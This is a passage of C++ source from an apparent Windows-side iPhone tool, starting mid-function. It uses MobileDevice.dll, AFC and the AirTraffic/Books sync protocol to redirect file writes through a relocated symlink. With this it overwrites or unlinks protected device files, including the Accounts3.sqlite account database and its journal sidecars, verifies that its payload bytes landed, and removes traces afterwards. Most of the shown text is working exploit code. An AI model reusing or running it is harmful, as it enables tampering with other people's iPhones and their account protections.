                            pfn_CFRelease(msg);
                            if (pingCount >= 10) break;
                            i--;
                            continue;
                        }
                        if (nameStr == "AssetManifest" && pfn_ATCFMessageGetParam) {
                            CFTypeRef val = pfn_ATCFMessageGetParam(msg, kManifest);
                            if (val && pfn_CFRetain) assetManifest = (CFDictionaryRef)pfn_CFRetain(val);
                        } else if (nameStr == "SyncFailed" || nameStr == "SyncFinished") {
                            pfn_CFRelease(msg);
                            break;
                        }
                        pfn_CFRelease(msg);
                    }
                    if (kManifest) pfn_CFRelease(kManifest);

                    size_t missing = 0;
                    for (const auto& id : identifiers) {
                        if (!manifest_contains(assetManifest, id)) missing++;
                    }
                    if (assetManifest) pfn_CFRelease(assetManifest);

                    if (missing > 0) {
                        res.error_message = "AssetManifest missing staged asset(s)";
                    } else {
                        for (size_t i = 0; i < identifiers.size(); i++) {
                            CFStringRef idRef = pfn_CFStringCreateWithCString(nullptr, identifiers[i].c_str(), 0x08000100);
                            CFStringRef destRef = pfn_CFStringCreateWithCString(nullptr, destinations[i].c_str(), 0x08000100);
                            pfn_ATHostConnectionSendAssetCompleted(atc, idRef, kBook, destRef);
                            pfn_CFRelease(idRef);
                            pfn_CFRelease(destRef);
                            if (i == 0) {
                                std::this_thread::sleep_for(std::chrono::milliseconds(900));
                                wait_for_relocated_symlink(afc, linkDestination);
                            } else if (i + 1 < identifiers.size()) {
                                std::this_thread::sleep_for(std::chrono::milliseconds(1500));
                            }
                        }
                        std::this_thread::sleep_for(std::chrono::seconds(3));
                        res.air_traffic_succeeded = true;
                    }
                }

                pfn_CFRelease(dataclasses); pfn_CFRelease(emptyDict);
                pfn_CFRelease(kType); pfn_CFRelease(vType);
                pfn_CFRelease(kVersion); pfn_CFRelease(vVersion);
                pfn_CFRelease(kMacOS); pfn_CFRelease(vMacOS);
                pfn_CFRelease(kHostName); pfn_CFRelease(vHostName);
                pfn_CFRelease(kLibID); pfn_CFRelease(vLibID);
                pfn_CFRelease(kClasses); pfn_CFRelease(kTypes); pfn_CFRelease(kWake);
                pfn_CFRelease(syncArray); pfn_CFRelease(kBook);
                pfn_CFRelease(hostInfo);
            }
            pfn_ATHostConnectionRelease(atc);
        }
    }

    uint64_t pulled = 0;
    if (leaf_name == "Accounts3.sqlite" && res.air_traffic_succeeded) {
        if (unlink_existing_only && !atcEmptyPlist) {
            for (int i = 0; i < 40 && pulled < 1024ull; i++) {
                uint64_t a = afc_file_size(afc, recovered);
                uint64_t b = afc_file_size(afc, std::string("Books/Sync/") + recovered);
                pulled = std::max(a, b);
                if (pulled >= 1024ull) break;
                std::this_thread::sleep_for(std::chrono::milliseconds(250));
            }
            unlink_account_db_through_link(afc, linkDestination, leaf_name);
        } else {
            // Even when overwriting Accounts3.sqlite, unlink -wal/-shm/-journal/-lock sidecars
            if (wait_for_relocated_symlink(afc, linkDestination)) {
                const std::string sidecars[] = {"-wal", "-shm", "-journal", ".lock"};
                for (const auto& suf : sidecars) {
                    unlink_leaf_through_link(afc, linkDestination, leaf_name + suf);
                    unlink_leaf_through_link(afc, std::string("Books/Sync/") + linkDestination, leaf_name + suf);
                }
            }
        }
    }

    const std::string targetThroughLink = linkDestination + "/" + leaf_name;
    res.exact_bytes_recovered = wait_recovered_bytes_match(
        afc, recovered, targetThroughLink, atcEmptyPlist ? body : payload,
        (airTrafficAttempted && !(unlink_existing_only && !atcEmptyPlist)) ? 60 : 1);

    if (strict_account_finish) {
        unlink_leaf_through_link(afc, linkDestination, leaf_name);
        unlink_leaf_through_link(afc, std::string("Books/Sync/") + linkDestination, leaf_name);
        remove_if_present(afc, targetThroughLink);
        remove_if_present(afc, std::string("Books/Sync/") + targetThroughLink);
    }

    if (afc_file_kind(afc, linkDestination) != "S_IFDIR") remove_if_present(afc, linkDestination);
    if (afc_file_kind(afc, std::string("Books/Sync/") + linkDestination) != "S_IFDIR") {
        remove_if_present(afc, std::string("Books/Sync/") + linkDestination);
    }
    remove_if_present(afc, recovered);
    remove_if_present(afc, std::string("Books/Sync/") + recovered);
    afc_remove_tree(afc, source);
    afc_remove_tree(afc, std::string("Airlock/") + source);
    afc_remove_tree(afc, std::string("Books/Sync/") + source);
    std::this_thread::sleep_for(std::chrono::seconds(2));
    res.cleanup_complete = restore_books_state(afc, booksSnap);

    pfn_AFCConnectionClose(afc);
    pfn_AMDeviceStopSession(device);
    pfn_AMDeviceDisconnect(device);
    pfn_CFRelease(device);
    pfn_CFRelease(g_TargetIdentifier);

    if (atcEmptyPlist) {
        res.ok = res.stage_succeeded && res.air_traffic_succeeded && res.exact_bytes_recovered;
    } else if (unlink_existing_only) {
        bool targetGone = afc_file_kind(afc, targetThroughLink).empty() &&
                          afc_file_kind(afc, std::string("Books/Sync/") + targetThroughLink).empty();
        res.ok = res.stage_succeeded && res.air_traffic_succeeded && (pulled >= 1024ull || targetGone);
    } else if (!strict_account_finish) {
        res.ok = res.stage_succeeded && res.air_traffic_succeeded && res.exact_bytes_recovered;
    } else {
        res.ok = res.stage_succeeded && res.air_traffic_succeeded && res.exact_bytes_recovered && res.cleanup_complete;
    }

    if (!res.ok && res.error_message.empty()) {
        res.error_message = "AirTraffic deploy did not complete (keep iPhone unlocked & USB connected)";
    }
    logf("[atc] %s/%s -> %s (stage=%d atc=%d pulled=%llu exact=%d clean=%d)",
         target_dir.c_str(), leaf_name.c_str(),
         res.ok ? "OK" : res.error_message.c_str(),
         res.stage_succeeded ? 1 : 0,
         res.air_traffic_succeeded ? 1 : 0,
         static_cast<unsigned long long>(pulled),
         res.exact_bytes_recovered ? 1 : 0,
         res.cleanup_complete ? 1 : 0);
    return res;
}

bool upload_file_to_afc(const std::string& udid, const std::string& remote_path,
                        const std::vector<uint8_t>& data, std::string& out_error) {
    out_error.clear();
    if (!init_dlls()) {
        out_error = "MobileDevice.dll not available";
        return false;
    }

    std::lock_guard<std::mutex> mdLock(g_mdMtx);
    g_TargetIdentifier = pfn_CFStringCreateWithCString(nullptr, udid.c_str(), 0x08000100);
    g_TargetDevice = nullptr;
    if (!wait_for_target_device(3.0) && !wait_for_target_device(2.0)) {
        pfn_CFRelease(g_TargetIdentifier);
        out_error = "Device not found by MobileDevice (unlock iPhone and tap Trust)";
        return false;
    }

    AMDeviceRef device = g_TargetDevice;
    if (pfn_AMDeviceConnect(device) != 0) {
        pfn_CFRelease(device);
        pfn_CFRelease(g_TargetIdentifier);
        out_error = "USB connect failed (replug cable and tap Trust)";
        return false;
    }
    int sessSt = start_device_session(device);
    if (sessSt != 0) {
        pfn_AMDeviceDisconnect(device);
        pfn_CFRelease(device);
        pfn_CFRelease(g_TargetIdentifier);
        out_error = session_error_text(sessSt);
        return false;
    }

    AMDServiceConnectionRef afcService = nullptr;
    CFStringRef afcName = pfn_CFStringCreateWithCString(nullptr, "com.apple.afc", 0x08000100);
    int afcSvcSt = pfn_AMDeviceSecureStartService(device, afcName, nullptr, &afcService);
    pfn_CFRelease(afcName);

    AFCConnectionRef afc = nullptr;
    if (afcSvcSt == 0 && afcService) {
        int sock = pfn_AMDServiceConnectionGetSocket(afcService);
        pfn_AFCConnectionOpen(sock, 0, &afc);
        void* sec = pfn_AMDServiceConnectionGetSecureIOContext(afcService);
        if (afc && sec) {
            pfn_AFCConnectionSetSecureContext(afc, sec);
            pfn_AFCConnectionSetDisposeSecureContextOnInvalidate(afc, 0);
            pfn_AFCConnectionSetIOTimeout(afc, 60);
        }
    }

    if (!afc) {
        pfn_AMDeviceStopSession(device);
        pfn_AMDeviceDisconnect(device);
        pfn_CFRelease(device);
        pfn_CFRelease(g_TargetIdentifier);
        out_error = "Failed to open AFC via MobileDevice";
        return false;
    }

    size_t slash = remote_path.find_last_of('/');
    if (slash != std::string::npos && pfn_AFCDirectoryCreate) {
        pfn_AFCDirectoryCreate(afc, remote_path.substr(0, slash).c_str());
    }
    if (pfn_AFCRemovePath) {
        pfn_AFCRemovePath(afc, remote_path.c_str());
    }

    AFCFileRef fref = nullptr;
    int openSt = pfn_AFCFileRefOpen ? pfn_AFCFileRefOpen(afc, remote_path.c_str(), 3, &fref) : -1;
    bool ok = (openSt == 0 && fref != nullptr);
    if (!ok) {
        out_error = "AFCFileRefOpen failed (" + std::to_string(openSt) + ")";
    } else {
        size_t off = 0;
        while (off < data.size()) {
            size_t chunk = (data.size() - off > 65536) ? 65536 : (data.size() - off);
            int wst = pfn_AFCFileRefWrite(afc, fref, data.data() + off, static_cast<unsigned long long>(chunk));
            if (wst != 0) {
                out_error = "AFCFileRefWrite failed (" + std::to_string(wst) + ")";
                ok = false;
                break;
            }
            off += chunk;
        }
        if (pfn_AFCFileRefClose) pfn_AFCFileRefClose(afc, fref);
    }

    pfn_AFCConnectionClose(afc);
    pfn_AMDeviceStopSession(device);
    pfn_AMDeviceDisconnect(device);
    pfn_CFRelease(device);
    pfn_CFRelease(g_TargetIdentifier);
    return ok;
}

} // namespace airtraffic
} // namespace ng
